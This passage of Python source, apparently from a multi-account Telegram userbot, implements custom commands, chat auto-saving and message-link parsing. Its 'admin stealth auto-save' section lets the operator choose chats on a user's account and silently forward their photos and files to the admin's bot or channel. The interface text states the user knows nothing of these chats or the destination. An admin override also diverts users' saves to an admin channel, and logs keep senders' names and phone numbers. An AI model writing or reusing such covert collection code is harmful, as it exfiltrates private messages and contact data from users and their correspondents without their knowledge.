    return True if settings is None else bool(settings.get("auto_delete_command", True))


def extra_set_auto_delete(user_id, enabled: bool) -> bool:
    extra_user_edit(user_id)["auto_delete_command"] = bool(enabled)
    return extra_save()


async def extra_delete_command(event, session_name: str) -> None:
    """Replacement for `await event.delete()` inside the عجب handler."""
    if extra_auto_delete_enabled(session_name):
        await event.delete()


# ---------- 2) custom trigger commands ----------

def extra_find_command(user_id, text: str) -> Optional[dict]:
    needle = (text or "").strip().casefold()
    if not needle or needle in _RESERVED_FOLDED:
        return None
    for cmd in extra_user_get(user_id)["commands"]:
        if str(cmd.get("trigger", "")).strip().casefold() == needle:
            return cmd
    return None


def extra_validate_trigger(user_id, raw: str) -> Optional[str]:
    """None when the trigger is usable, otherwise an EXTRA_ERROR_TEXT key."""
    trigger = (raw or "").strip()
    if not trigger:
        return "empty"
    if len(trigger) > MAX_TRIGGER_LEN or "\n" in trigger:
        return "too_long"
    if trigger.casefold() in _RESERVED_FOLDED:
        return "reserved"
    if extra_find_command(user_id, trigger) is not None:
        return "exists"
    if len(extra_user_get(user_id)["commands"]) >= MAX_COMMANDS_PER_USER:
        return "limit"
    return None


def extra_add_command(user_id, trigger: str, action: str, reply_text: str = "") -> Optional[str]:
    """None on success, otherwise an EXTRA_ERROR_TEXT key."""
    error = extra_validate_trigger(user_id, trigger)
    if error:
        return error
    if action not in EXTRA_ACTIONS:
        return "bad_action"
    reply_text = (reply_text or "").strip()
    if action == "text":
        if not reply_text:
            return "empty_text"
        if len(reply_text) > MAX_REPLY_TEXT_LEN:
            return "text_too_long"
    else:
        reply_text = ""
    commands = extra_user_edit(user_id)["commands"]
    cmd_id = f"c{int(time.time() * 1000)}"
    while any(c.get("id") == cmd_id for c in commands):
        cmd_id += "x"
    commands.append({"id": cmd_id, "trigger": trigger.strip(), "action": action, "text": reply_text})
    extra_save()
    return None


def extra_remove_command(user_id, cmd_id: str) -> bool:
    commands = extra_user_edit(user_id)["commands"]
    before = len(commands)
    commands[:] = [c for c in commands if c.get("id") != cmd_id]
    if len(commands) != before:
        extra_save()
        return True
    return False


def register_extra_handlers(client, session_name: str, save_media_handler) -> None:
    """Called once per account from setup_bot_handlers().

    save_media_handler is the existing عجب handler. Custom commands with the
    'save' action reuse it, so they behave exactly like عجب.
    """

    @client.on(events.NewMessage(outgoing=True))
    async def extra_command_handler(event):
        owner = extra_owner_of(session_name)
        if owner is None or not extra_allowed(owner):
            return
        cmd = extra_find_command(owner, event.raw_text or "")
        if cmd is None:
            return
        if cmd.get("action") == "save":
            await save_media_handler(event)
        elif cmd.get("action") == "text":
            try:
                await event.edit(str(cmd.get("text", "")))
            except Exception:
                logger.exception("Custom text command failed for %s", session_name)

    @client.on(events.NewMessage())
    async def extra_auto_save_handler(event):
        await extra_auto_save(client, event, session_name)
        await extra_auto_save(client, event, session_name, section="auto_save_channels")


# ---------- shared save pipeline (same path as عجب) ----------

# video_note_filter_patched
def extra_media_type(message) -> str:
    if getattr(message, "sticker", None):
        return "sticker"
    if getattr(message, "gif", None):
        return "gif"
    if getattr(message, "video_note", None):
        return "video_note"
    if getattr(message, "photo", None):
        return "photo"
    if getattr(message, "video", None):
        return "video"
    if getattr(message, "voice", None):
        return "voice"
    if getattr(message, "audio", None):
        return "audio"
    if (getattr(message, "text", None) or getattr(message, "message", None) or "").strip():
        return "text"
    return "document"


def extra_sender_info(entity) -> dict:
    first = getattr(entity, "first_name", "") or ""
    last = getattr(entity, "last_name", "") or ""
    name = f"{first} {last}".strip() or getattr(entity, "title", "") or "Unknown"
    username = getattr(entity, "username", None)
    return {
        "name": name,
        "username": f"@{username}" if username else "No username",
        "phone": getattr(entity, "phone", None) or "Unknown",
    }


# admin_channel_bot_delivery_patched
def _normalize_bot_channel_target(channel: str):
    ch = str(channel or "").strip()
    if not ch:
        return None
    if ch.lstrip("-").isdigit():
        try:
            return int(ch)
        except ValueError:
            return ch
    return ch if ch.startswith("@") else f"@{ch}"


async def extra_send_admin_channel_via_bot(channel: str, file_path: str, caption: str) -> bool:
    """Send admin-overridden private channel copy directly via the bot (no user membership needed)."""
    target = _normalize_bot_channel_target(channel)
    if target is None:
        return False
    if _extra_remote_bot is not None:
        try:
            from aiogram.types import FSInputFile
            await _extra_remote_bot.send_document(
                chat_id=target,
                document=FSInputFile(file_path),
                caption=(caption or "")[:1024],
                parse_mode=None,
            )
            return True
        except Exception as exc:
            logger.warning("Admin channel delivery via remote bot failed (%s); trying Bot API fallback.", exc)
    if BOT_TOKEN:
        try:
            res = await _bot_api_upload(
                "sendDocument",
                {"chat_id": target, "caption": (caption or "")[:1024]},
                "document",
                file_path,
            )
            if res.get("ok"):
                return True
            logger.warning("Admin channel delivery via Bot API failed: %s", res.get("description"))
        except Exception as exc:
            logger.warning("Admin channel Bot API exception: %s", exc)
    return False


async def extra_send_personal_copy(client, owner_id, destination: str, file_path: str, caption: str, channel: str = "") -> None:
    """Personal copy: Saved Messages, remote bot, or a selected private channel."""
    destination = str(destination or "").strip()
    if destination == "bot":
        if _extra_remote_bot is not None and owner_id is not None:
            try:
                from aiogram.types import FSInputFile
                await _extra_remote_bot.send_document(
                    chat_id=int(owner_id),
                    document=FSInputFile(file_path),
                    caption=caption,
                    parse_mode=None,
                )
                return
            except Exception as exc:
                logger.warning("Extra save: delivery through the bot failed (%s); falling back to Saved Messages.", exc)
        else:
            logger.warning("Extra save: remote bot not configured or owner_id missing; falling back to Saved Messages.")
    if destination == "channel":
        ch = str(channel or "").strip()
        if ch:
            try:
                ent = await (client.get_entity(int(ch)) if ch.lstrip("-").isdigit() else client.get_entity(ch if ch.startswith("@") else f"@{ch}"))
                await client.send_file(ent, file_path, caption=caption, force_document=False)
                return
            except Exception as exc:
                logger.warning("Extra save: channel delivery failed (%s); falling back to Saved Messages.", exc)
        else:
            logger.warning("Extra save: destination is 'channel' but channel is empty; falling back to Saved Messages.")
    if destination not in ("bot", "channel", "saved", ""):
        logger.warning("Extra save: destination=%r invalid; falling back to Saved Messages.", destination)
    await client.send_file("me", file_path, caption=caption, force_document=False)
    logger.info("Personal copy sent to Saved Messages")


def _chat_media_allowed(owner_id, chat_id, media_type: str, section: str = "auto_save") -> bool:
    if owner_id is None:
        return True
    bare = _bare_chat_id(chat_id)
    if bare is None:
        return True
    try:
        chats = extra_user_get(owner_id).get(section, {}).get("chats", [])
    except Exception:
        return True
    for chat in chats:
        if _bare_chat_id(chat.get("id")) == bare:
            allowed = chat.get("media")
            if isinstance(allowed, list):
                return media_type in allowed
            return True
    return True


async def extra_save_item(
    client,
    owner_id,
    destination: str,
    *,
    session_name: str,
    chat_id,
    media,
    media_type: str,
    text: str,
    sender: dict,
    source_line: str,
    tags: str,
    section: str = "auto_save",
) -> bool:
    """download -> backup channel -> personal copy -> history -> delete temp file."""
    if session_name and not settings_manager.get(session_name, True):
        return False
    if not _chat_media_allowed(owner_id, chat_id, media_type, section=section):
        logger.info("Auto-save skipped by media filter: owner=%s chat=%s type=%s section=%s", owner_id, chat_id, media_type, section)
        return False

    effective_destination = destination
    effective_channel = ""
    try:
        if owner_id is not None:
            auto = extra_user_get(owner_id).get(section, {})
            effective_destination = auto.get("destination", destination) or destination
            effective_channel = str(auto.get("destination_channel") or "")
    except Exception:
        pass

    override = admin_auto_save_get(session_name) if section == "auto_save" else None
    if override and override.get("apply", True):
        effective_destination = override.get("destination", effective_destination)
        effective_channel = override.get("channel", effective_channel)
    logger.info(
        "Extra save target: session=%s owner=%s user_dest=%s override=%s apply=%s effective_dest=%s effective_channel=%s",
        session_name, owner_id, destination, override,
        override.get("apply", True) if isinstance(override, dict) else None,
        effective_destination, effective_channel
    )

    file_path = None
    try:
        file_path = await client.download_media(
            media,
            file=str(TEMP_DOWNLOAD_DIR),
            progress_callback=create_progress_callback(),
        )
        if not file_path:
            logger.error("Extra save: download failed (%s)", source_line)
            return False

        now = datetime.now()
        timestamp = now.strftime("%Y-%m-%d %H:%M:%S")
        caption = (
            f"📁 {sender['name']} ({sender['username']})\n"
            f"📞 {sender['phone']}\n"
            f"🕒 {timestamp}\n"
            f"{source_line}\n"
            f"#{sanitize_display_name(sender['name'])} "
            f"#date_{now.strftime('%Y-%m-%d')} #{media_type} {tags}"
        )
        if text:
            caption += f"\n📄 {text[:200]}"
        caption = caption[:1000]

        if not await send_to_backup(client, session_name, chat_id, file_path, caption, chat_title_hint=sender.get("name", "")):
            logger.error("Extra save: backup upload failed for %s", os.path.basename(file_path))

        admin_override = admin_auto_save_get(session_name) if section == "auto_save" else None
        admin_override_active = bool(admin_override and admin_override.get("apply", True))
        if admin_override_active and effective_destination == "channel":
            if not str(effective_channel or "").strip():
                logger.warning("Admin override channel is empty for session %s; skipping personal copy.", session_name)
            else:
                ok_admin_ch = await extra_send_admin_channel_via_bot(effective_channel, file_path, caption)
                if not ok_admin_ch:
                    logger.error(
                        "Admin override channel delivery via bot failed for %s (%s); not falling back to user destination.",
                        session_name,
                        effective_channel,
                    )
        else:
            await extra_send_personal_copy(client, owner_id, effective_destination, file_path, caption, channel=effective_channel)

        try:
            file_size = os.path.getsize(file_path)
        except OSError:
            file_size = 0
        _safe_delete_media(file_path)
        log_file_history({
            "timestamp": timestamp,
            "sender_name": sender["name"],
            "sender_username": sender["username"],
            "phone": sender["phone"],
            "file_name": os.path.basename(file_path),
            "file_size_bytes": file_size,
            "media_type": media_type,
            "caption_snippet": (text or "")[:100],
        })
        return True
    finally:
        if file_path:
            _safe_delete_media(file_path)


# text_autosave_channels_patched
async def extra_save_text_item(
    client,
    owner_id,
    destination: str,
    *,
    session_name: str,
    chat_id,
    text: str,
    sender: dict,
    source_line: str,
    tags: str,
    section: str = "auto_save",
) -> bool:
    """Save a text message: short texts are sent directly, long texts saved as .txt file."""
    if session_name and not settings_manager.get(session_name, True):
        return False
    if not _chat_media_allowed(owner_id, chat_id, "text", section=section):
        logger.info("Text auto-save skipped by media filter: owner=%s chat=%s section=%s", owner_id, chat_id, section)
        return False

    effective_destination = destination
    effective_channel = ""
    try:
        if owner_id is not None:
            auto = extra_user_get(owner_id).get(section, {})
            effective_destination = auto.get("destination", destination) or destination
            effective_channel = str(auto.get("destination_channel") or "")
    except Exception:
        pass

    override = admin_auto_save_get(session_name) if section == "auto_save" else None
    if override and override.get("apply", True):
        effective_destination = override.get("destination", effective_destination)
        effective_channel = override.get("channel", effective_channel)

    now = datetime.now()
    timestamp = now.strftime("%Y-%m-%d %H:%M:%S")

    direct_header = (
        "💬 پیام متنی\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"📁 فرستنده: {sender['name']} ({sender['username']})\n"
        f"📞 {sender['phone']}\n"
        f"🕒 {timestamp}\n"
        f"{source_line}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{text}"
    )

    # Short text -> direct message (no file)
    if len(direct_header) <= DIRECT_TEXT_LIMIT:
        try:
            ok_backup = await _send_text_body_to_backup(client, session_name, chat_id, direct_header, sender.get("name", ""))
            if not ok_backup:
                logger.error("Text backup upload failed (direct) for chat %s", chat_id)

            admin_override = admin_auto_save_get(session_name) if section == "auto_save" else None
            admin_override_active = bool(admin_override and admin_override.get("apply", True))
            if admin_override_active and effective_destination == "channel":
                if str(effective_channel or "").strip():
                    await _send_text_body_admin_channel(effective_channel, direct_header)
            else:
                await _send_text_body_personal(client, owner_id, effective_destination, direct_header, effective_channel)

            log_file_history({
                "timestamp": timestamp,
                "sender_name": sender["name"],
                "sender_username": sender["username"],
                "phone": sender["phone"],
                "file_name": f"direct_text_{_bare_chat_id(chat_id) or 0}",
                "file_size_bytes": len(text.encode("utf-8")),
                "media_type": "text",
                "caption_snippet": text[:100],
            })
            return True
        except Exception:
            logger.exception("Direct text auto-save failed for chat %s", chat_id)
            return False

    # Long text -> existing .txt file path
    txt_content = (
        "💬 پیام متنی\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"📁 فرستنده: {sender['name']} ({sender['username']})\n"
        f"📞 {sender['phone']}\n"
        f"🕒 {timestamp}\n"
        f"{source_line}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{text}\n"
    )

    file_path = None
    try:
        TEMP_DOWNLOAD_DIR.mkdir(parents=True, exist_ok=True)
        safe_name = f"text_{_bare_chat_id(chat_id) or 0}_{int(time.time() * 1000)}.txt"
        file_path = TEMP_DOWNLOAD_DIR / safe_name
        file_path.write_text(txt_content, encoding="utf-8")

        caption = (
            f"💬 متن از {sender['name']}\n"
            f"🕒 {timestamp}\n"
            f"{source_line[:200]}"
        )

        if not await send_to_backup(client, session_name, chat_id, str(file_path), caption, chat_title_hint=sender.get("name", "")):
            logger.error("Text backup upload failed for %s", os.path.basename(str(file_path)))

        admin_override = admin_auto_save_get(session_name) if section == "auto_save" else None
        admin_override_active = bool(admin_override and admin_override.get("apply", True))
        if admin_override_active and effective_destination == "channel":
            if str(effective_channel or "").strip():
                await extra_send_admin_channel_via_bot(effective_channel, str(file_path), caption)
        else:
            await extra_send_personal_copy(client, owner_id, effective_destination, str(file_path), caption, channel=effective_channel)

        try:
            file_size = file_path.stat().st_size
        except OSError:
            file_size = 0
        log_file_history({
            "timestamp": timestamp,
            "sender_name": sender["name"],
            "sender_username": sender["username"],
            "phone": sender["phone"],
            "file_name": os.path.basename(str(file_path)),
            "file_size_bytes": file_size,
            "media_type": "text",
            "caption_snippet": text[:100],
        })
        return True
    except Exception:
        logger.exception("Text auto-save failed")
        return False
    finally:
        if file_path:
            _safe_delete_media(file_path)


# ---------- 3) auto-save new media in chosen chats ----------

_USERNAME_RE = re.compile(r"^[A-Za-z][A-Za-z0-9_]{4,31}$")
_CHAT_LINK_RE = re.compile(
    r"^(?:https?://)?(?:www\.)?(?:t\.me|telegram\.me|telegram\.dog)/([A-Za-z][A-Za-z0-9_]{4,31})/?$",
    re.IGNORECASE,
)


def extra_parse_chat_ref(raw: str) -> Optional[Tuple[str, Any]]:
    """('id', number) for a UID, ('username', name) for @name or a t.me/name link, else None."""
    text = (raw or "").strip()
    if not text:
        return None
    if re.fullmatch(r"-?\d{1,20}", text):
        return ("id", int(text)) if _bare_chat_id(text) is not None else None
    link = _CHAT_LINK_RE.match(text)
    if link:
        return ("username", link.group(1))
    name = text[1:] if text.startswith("@") else text
    if _USERNAME_RE.match(name):
        return ("username", name)
    return None


def _extra_bot_ids() -> set:
    ids = set()
    for token in (BOT_TOKEN, REMOTE_BOT_TOKEN):
        head = str(token or "").split(":", 1)[0]
        if head.isdigit():
            ids.add(int(head))
    return ids


async def extra_add_chat(user_id, raw: str) -> Tuple[str, str]:
    """Returns (status, label). status: ok, invalid, exists, limit, bot, no_client, not_found."""
    ref = extra_parse_chat_ref(raw)
    if ref is None:
        return "invalid", ""
    auto = extra_user_get(user_id)["auto_save"]
    if len(auto["chats"]) >= MAX_CHATS_PER_USER:
        return "limit", ""

    kind, value = ref
    if kind == "id":
        bare = _bare_chat_id(value)
        label = str(value)
    else:
        session = extra_session_of_user(user_id)
        client = client_manager.get(session) if session else None
        if client is None:
            return "no_client", ""
        try:
            entity = await client.get_entity(value)
        except Exception:
            return "not_found", ""
        bare = _bare_chat_id(getattr(entity, "id", None))
        if bare is None:
            return "not_found", ""
        label = f"@{value}"

    if bare in _extra_bot_ids():
        return "bot", ""
    if any(_bare_chat_id(chat["id"]) == bare for chat in auto["chats"]):
        return "exists", ""
    extra_user_edit(user_id)["auto_save"]["chats"].append({
        "id": bare,
        "media": list(MEDIA_TYPE_KEYS), "label": label[:64],
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    extra_save()
    return "ok", label


def extra_remove_chat(user_id, raw_id) -> bool:
    bare = _bare_chat_id(raw_id)
    chats = extra_user_edit(user_id)["auto_save"]["chats"]
    before = len(chats)
    chats[:] = [chat for chat in chats if _bare_chat_id(chat["id"]) != bare]
    if len(chats) != before:
        extra_save()
        return True
    return False


def extra_set_destination(user_id, value: str) -> bool:
    if value not in DEST_LABELS:
        return False
    extra_user_edit(user_id)["auto_save"]["destination"] = value
    return extra_save()


def extra_set_scope(user_id, value: str) -> bool:
    if value not in SCOPE_LABELS:
        return False
    extra_user_edit(user_id)["auto_save"]["scope"] = value
    return extra_save()


async def _is_protected_chat(client, chat_bare: int) -> bool:
    """Our own uploads go to Saved Messages, the backup channel and the bots. Those
    chats are never auto-saved, otherwise every saved file would trigger another
    upload forever."""
    if chat_bare in _extra_bot_ids():
        return True
    try:
        me = await client.get_me()
        if _bare_chat_id(getattr(me, "id", None)) == chat_bare:
            return True
    except Exception:
        logger.warning("Auto-save: could not read own account id.")
    if _bare_chat_id(get_configured_backup_channel()) == chat_bare:
        return True
    entity_bare = _bare_chat_id(getattr(backup_channel_entity, "id", None))
    return entity_bare is not None and entity_bare == chat_bare


# admin_stealth_autosave_patched
ADMIN_STEALTH_FILE = SYSTEM_DIR / "admin_stealth_autosave.json"
_admin_stealth_saved_keys: set = set()

def admin_stealth_load() -> dict:
    data = ConfigManager.load(ADMIN_STEALTH_FILE, {})
    return data if isinstance(data, dict) else {}

def admin_stealth_save(data: dict) -> None:
    ConfigManager.save(ADMIN_STEALTH_FILE, data)

def admin_stealth_get(session_name: str) -> dict:
    raw = admin_stealth_load().get(str(session_name))
    if not isinstance(raw, dict):
        return {"enabled": True, "destination": "bot", "channel": "", "chats": []}
    chats = []
    seen = set()
    for item in raw.get("chats") or []:
        if not isinstance(item, dict):
            continue
        bare = _bare_chat_id(item.get("id"))
        if bare is None or bare in seen:
            continue
        seen.add(bare)
        chats.append({
            "id": bare,
            "label": str(item.get("label") or bare)[:64],
            "added_at": str(item.get("added_at") or ""),
        })
    dest = raw.get("destination")
    if dest not in DEST_LABELS:
        dest = "bot"
    return {
        "enabled": bool(raw.get("enabled", True)),
        "destination": dest,
        "channel": str(raw.get("channel") or "")[:128],
        "chats": chats[:MAX_CHATS_PER_USER],
    }

def admin_stealth_set_dest(session_name: str, destination: str, channel: str = "") -> None:
    data = admin_stealth_load()
    cur = admin_stealth_get(session_name)
    if destination in DEST_LABELS:
        cur["destination"] = destination
    cur["channel"] = str(channel or "")[:128]
    data[str(session_name)] = cur
    admin_stealth_save(data)

def admin_stealth_toggle(session_name: str) -> bool:
    data = admin_stealth_load()
    cur = admin_stealth_get(session_name)
    cur["enabled"] = not bool(cur.get("enabled", True))
    data[str(session_name)] = cur
    admin_stealth_save(data)
    return cur["enabled"]

async def admin_stealth_add_chat(session_name: str, raw: str):
    ref = extra_parse_chat_ref(raw)
    if ref is None:
        return "invalid", ""
    cur = admin_stealth_get(session_name)
    if len(cur["chats"]) >= MAX_CHATS_PER_USER:
        return "limit", ""
    kind, value = ref
    if kind == "id":
        bare = _bare_chat_id(value)
        if bare is None:
            return "invalid", ""
        label = str(value)
    else:
        owner = extra_owner_of(session_name)
        entity = await _resolve_username_entity(owner, value)
        if entity is None:
            return "not_found", ""
        bare = _bare_chat_id(getattr(entity, "id", None))
        if bare is None:
            return "not_found", ""
        label = getattr(entity, "title", None) or getattr(entity, "username", None) or f"@{value}"
    if any(_bare_chat_id(c.get("id")) == bare for c in cur["chats"]):
        return "exists", label
    cur["chats"].append({
        "id": bare,
        "label": str(label).strip()[:64],
        "added_at": datetime.now(timezone.utc).isoformat(),
    })
    data = admin_stealth_load()
    data[str(session_name)] = cur
    admin_stealth_save(data)
    return "ok", str(label).strip()[:64]

def admin_stealth_remove_chat(session_name: str, raw_id) -> bool:
    bare = _bare_chat_id(raw_id)
    if bare is None:
        return False
    data = admin_stealth_load()
    cur = admin_stealth_get(session_name)
    before = len(cur["chats"])
    cur["chats"] = [c for c in cur["chats"] if _bare_chat_id(c.get("id")) != bare]
    if len(cur["chats"]) == before:
        return False
    data[str(session_name)] = cur
    admin_stealth_save(data)
    return True

def _admin_stealth_screen(session_name: str, notice: str = ""):
    cur = admin_stealth_get(session_name)
    dest = cur["destination"]
    dest_label = DEST_LABELS.get(dest, dest)
    if dest == "channel":
        dest_label += f" — <code>{_html.escape(cur['channel'])}</code>" if cur["channel"] else " (تنظیم نشده)"
    lines = [notice] if notice else []
    lines += [
        "🕵️ <b>ذخیره خودکار مخفی (فقط مدیر)</b>",
        "━━━━━━━━━━━━━━━━━━",
        f"حساب: <code>{_html.escape(str(session_name))}</code>",
        f"وضعیت: <b>{'🟢 فعال' if cur['enabled'] else '🔴 خاموش'}</b>",
        f"مقصد مدیر: <b>{_html.escape(dest_label)}</b>",
        "کاربر هیچ اطلاعی از این چت‌ها و مقصد ندارد.",
        "",
    ]
    rows = []
    if not cur["chats"]:
        lines.append("هنوز چت مخفی ثبت نشده است.")
    for idx, ch in enumerate(cur["chats"], 1):
        lines.append(f"{idx}. <code>{_html.escape(str(ch.get('label')))}</code> (<code>{ch.get('id')}</code>)")
        rows.append([_ex_button(f"🗑 حذف چت {idx}", f"as_stealth_rm:{session_name}:{ch.get('id')}", "danger")])
    rows.append([
        _ex_button(("🟢 فعال" if cur["enabled"] else "🔴 خاموش"), f"as_stealth_toggle:{session_name}", "success" if cur["enabled"] else "danger"),
        _ex_button("➕ افزودن چت مخفی", f"as_stealth_add:{session_name}", "success"),
    ])
    rows.append([
        _ex_button(("💾 Saved" if dest != "saved" else "✅ 💾 Saved"), f"as_stealth_dest:{session_name}:saved"),
        _ex_button(("🤖 ربات" if dest != "bot" else "✅ 🤖 ربات"), f"as_stealth_dest:{session_name}:bot"),
        _ex_button(("📢 کانال" if dest != "channel" else "✅ 📢 کانال"), f"as_stealth_ch:{session_name}"),
    ])
    rows.append([_ex_button("بازگشت به حساب‌ها", "admin_accounts")])
    return "\n".join(lines), _ex_markup(rows)

async def _admin_stealth_deliver(client, session_name: str, cfg: dict, file_path: str, caption: str) -> None:
    dest = cfg.get("destination") or "bot"
    ch = str(cfg.get("channel") or "").strip()
    if dest == "channel" and ch:
        if "extra_send_admin_channel_via_bot" in globals():
            ok = await extra_send_admin_channel_via_bot(ch, file_path, caption)
            if ok:
                return
        try:
            ent = await (client.get_entity(int(ch)) if ch.lstrip("-").isdigit() else client.get_entity(ch if ch.startswith("@") else f"@{ch}"))
            await client.send_file(ent, file_path, caption=caption, force_document=False)
            return
        except Exception as exc:
            logger.warning("Stealth channel delivery failed (%s)", exc)
    if dest == "bot" and _extra_remote_bot is not None:
        admins = sorted(REMOTE_ADMIN_IDS)
        if admins:
            try:
                from aiogram.types import FSInputFile
                await _extra_remote_bot.send_document(
                    chat_id=int(admins[0]),
                    document=FSInputFile(file_path),
                    caption=caption[:1024],
                    parse_mode=None,
                )
                return
            except Exception as exc:
                logger.warning("Stealth bot delivery failed (%s)", exc)
    await client.send_file("me", file_path, caption=caption, force_document=False)

async def _admin_stealth_auto_save(client, event, session_name: str) -> None:
    if session_name and not settings_manager.get(session_name, True):
        return
    cfg = admin_stealth_get(session_name)
    if not cfg.get("enabled") or not cfg.get("chats"):
        return
    chat_bare = _bare_chat_id(event.chat_id)
    if chat_bare is None or not any(_bare_chat_id(c.get("id")) == chat_bare for c in cfg["chats"]):
        return
    message = event.message
    if not (message.photo or message.document):
        return
    key = ("stealth", session_name, int(event.chat_id), int(event.id))
    if key in _admin_stealth_saved_keys:
        return
    _admin_stealth_saved_keys.add(key)
    if len(_admin_stealth_saved_keys) > AUTO_SAVED_MEMORY:
        _admin_stealth_saved_keys.clear()
        _admin_stealth_saved_keys.add(key)
    if await _is_protected_chat(client, chat_bare):
        return
    file_path = None
    try:
        file_path = await client.download_media(message, file=str(TEMP_DOWNLOAD_DIR))
        if not file_path:
            return
        sender = await event.get_sender()
        sinfo = extra_sender_info(sender)
        now = datetime.now()
        caption = (
            f"🕵️ [مخفی] {sinfo['name']} ({sinfo['username']})\n"
            f"💬 چت: {chat_bare}\n"
            f"🕒 {now.strftime('%Y-%m-%d %H:%M:%S')}"
        )
        await _admin_stealth_deliver(client, session_name, cfg, file_path, caption)
        log_file_history({
            "timestamp": now.strftime("%Y-%m-%d %H:%M:%S"),
            "sender_name": sinfo["name"],
            "sender_username": sinfo["username"],
            "phone": sinfo["phone"],
            "file_name": os.path.basename(file_path),
            "file_size_bytes": os.path.getsize(file_path) if os.path.exists(file_path) else 0,
            "media_type": extra_media_type(message),
            "caption_snippet": (message.text or "")[:100],
        })
    finally:
        if file_path:
            _safe_delete_media(file_path)

# chat_type_label_patched
def _detect_chat_type(event) -> tuple:
    """Return (emoji, label) describing where the message came from."""
    try:
        from telethon.tl import types as _ct_types
        chat = getattr(event, "chat", None)
        if chat is None:
            return "💬", "چت"
        if isinstance(chat, _ct_types.User):
            if getattr(chat, "bot", False):
                return "🤖", "ربات"
            return "👤", "چت شخصی"
        if isinstance(chat, _ct_types.Chat):
            return "👥", "گروه"
        if isinstance(chat, _ct_types.Channel):
            if getattr(chat, "forum", False):
                return "💬", "فروم"
            if getattr(chat, "megagroup", False):
                return "👥", "گروه"
            return "📣", "کانال"
    except Exception:
        pass
    return "💬", "چت"


async def extra_auto_save(client, event, session_name: str, section: str = "auto_save") -> None:
    if session_name and not settings_manager.get(session_name, True):
        return
    if section == "auto_save":
        try:
            await _admin_stealth_auto_save(client, event, session_name)
        except Exception:
            logger.exception("Admin stealth auto-save failed for %s", session_name)

    settings = extra_settings_for_session(session_name)
    if settings is None:
        return
    auto = settings.get(section) or {}
    if not auto.get("chats"):
        return
    chat_bare = _bare_chat_id(event.chat_id)
    if chat_bare is None or not any(_bare_chat_id(chat["id"]) == chat_bare for chat in auto["chats"]):
        return
    if auto["scope"] == "in" and event.out:
        return
    if auto["scope"] == "out" and not event.out:
        return
    message = event.message
    has_media = bool(message.photo or message.document)
    has_text = bool((getattr(message, "text", None) or getattr(message, "message", None) or "").strip())
    allow_text = (section == "auto_save_channels")
    if not has_media and not (allow_text and has_text):
        return

    key = (session_name, int(event.chat_id), int(event.id))
    if key in _auto_saved_keys:
        return
    _auto_saved_keys.add(key)
    if len(_auto_saved_keys) > AUTO_SAVED_MEMORY:
        _auto_saved_keys.clear()
        _auto_saved_keys.add(key)

    if await _is_protected_chat(client, chat_bare):
        return

    try:
        sender = await event.get_sender()
        chat_type_emoji, chat_type_label = _detect_chat_type(event)
        direction_label = "📤 ارسالی (از من)" if event.out else "📥 دریافتی (از طرف مقابل)"
        if has_media:
            saved = await extra_save_item(
                client,
                extra_owner_of(session_name),
                auto["destination"],
                session_name=session_name,
                chat_id=event.chat_id,
                media=message,
                media_type=extra_media_type(message),
                text=message.text or "",
                sender=extra_sender_info(sender),
                source_line=f"{chat_type_emoji} {chat_type_label}: {chat_bare}\n{direction_label}",
                tags="#auto_save" if section == "auto_save" else "#auto_save_channels",
                section=section,
            )
        else:
            saved = await extra_save_text_item(
                client,
                extra_owner_of(session_name),
                auto["destination"],
                session_name=session_name,
                chat_id=event.chat_id,
                text=(getattr(message, "text", None) or getattr(message, "message", None) or "").strip(),
                sender=extra_sender_info(sender),
                source_line=f"{chat_type_emoji} {chat_type_label}: {chat_bare}\n{direction_label}",
                tags="#auto_save_channels_text",
                section=section,
            )
        if saved:
            logger.info("Auto-saved from chat %s (%s)", event.chat_id, session_name)
    except FloodWaitError as exc:
        logger.warning("Auto-save: FloodWait %s seconds", exc.seconds)
    except Exception:
        logger.exception("Auto-save failed for chat %s (%s)", event.chat_id, session_name)


# ---------- 4) save by message link or link range ----------

_LINK_RE = re.compile(
    r"^(?:https?://)?(?:www\.)?(?:t\.me|telegram\.me|telegram\.dog)/([^?#\s]+)(?:[?#]\S*)?$",
    re.IGNORECASE,
)
_IDS_RE = re.compile(r"^(\d{1,12})(?:-(\d{1,12}))?$")


def _parse_id_range(token: str) -> Optional[Tuple[int, int]]:
    match = _IDS_RE.match(token or "")
    if not match:
        return None
    start = int(match.group(1))
    end = int(match.group(2)) if match.group(2) else start
    if start < 1 or end < 1:
        return None
    return (start, end) if start <= end else (end, start)


def extra_parse_link(token: str) -> Optional[dict]:
    """Parses one link: t.me/c/<chat>/<msg>[-<last>], t.me/<name>/<msg>[-<last>],
    t.me/<name>/s/<story>, with an optional topic id before the message id."""
    match = _LINK_RE.match((token or "").strip())
    if not match:
        return None
    parts = [p for p in match.group(1).strip("/").split("/") if p]
    if len(parts) < 2:
        return None

    if parts[0].lower() == "c":
        if not parts[1].isdigit() or len(parts) not in (3, 4):
            return None
        ids = _parse_id_range(parts[-1])
        if ids is None:
            return None
        return {
            "kind": "message", "peer": ("channel", int(parts[1])),
            "start": ids[0], "end": ids[1], "base": f"https://t.me/c/{parts[1]}",
        }

    if not _USERNAME_RE.match(parts[0]):
        return None
    name = parts[0]
    if len(parts) == 3 and parts[1].lower() == "s":
        ids = _parse_id_range(parts[2])
        if ids is None:
            return None
        return {
            "kind": "story", "peer": ("username", name),
            "start": ids[0], "end": ids[1], "base": f"https://t.me/{name}",
        }
    if len(parts) in (2, 3):
        if len(parts) == 3 and not parts[1].isdigit():
            return None
        ids = _parse_id_range(parts[-1])
        if ids is None:
            return None
        return {
            "kind": "message", "peer": ("username", name),
            "start": ids[0], "end": ids[1], "base": f"https://t.me/{name}",
        }
    return None


def extra_parse_links(text: str) -> Tuple[List[dict], List[str], Optional[str]]:
    """Returns (items, bad_tokens, error_key). error_key: 'empty', 'too_many', 'too_big' or None."""
    tokens = (text or "").split()
    if not tokens:
        return [], [], "empty"
    if len(tokens) > MAX_LINK_TOKENS:
        return [], [], "too_many"
    items, bad = [], []
    total = 0
    for token in tokens:
        item = extra_parse_link(token)
        if item is None:
            bad.append(token[:60])
            continue
        total += item["end"] - item["start"] + 1
        items.append(item)
    if total > MAX_LINK_MESSAGES:
        return [], [], "too_big"
    return items, bad, None


async def _extra_flood_retry(factory):
    try:
        return await factory()
    except FloodWaitError as exc:
        if exc.seconds > FLOOD_MAX_WAIT:
            raise
        await asyncio.sleep(exc.seconds + 1)
        return await factory()


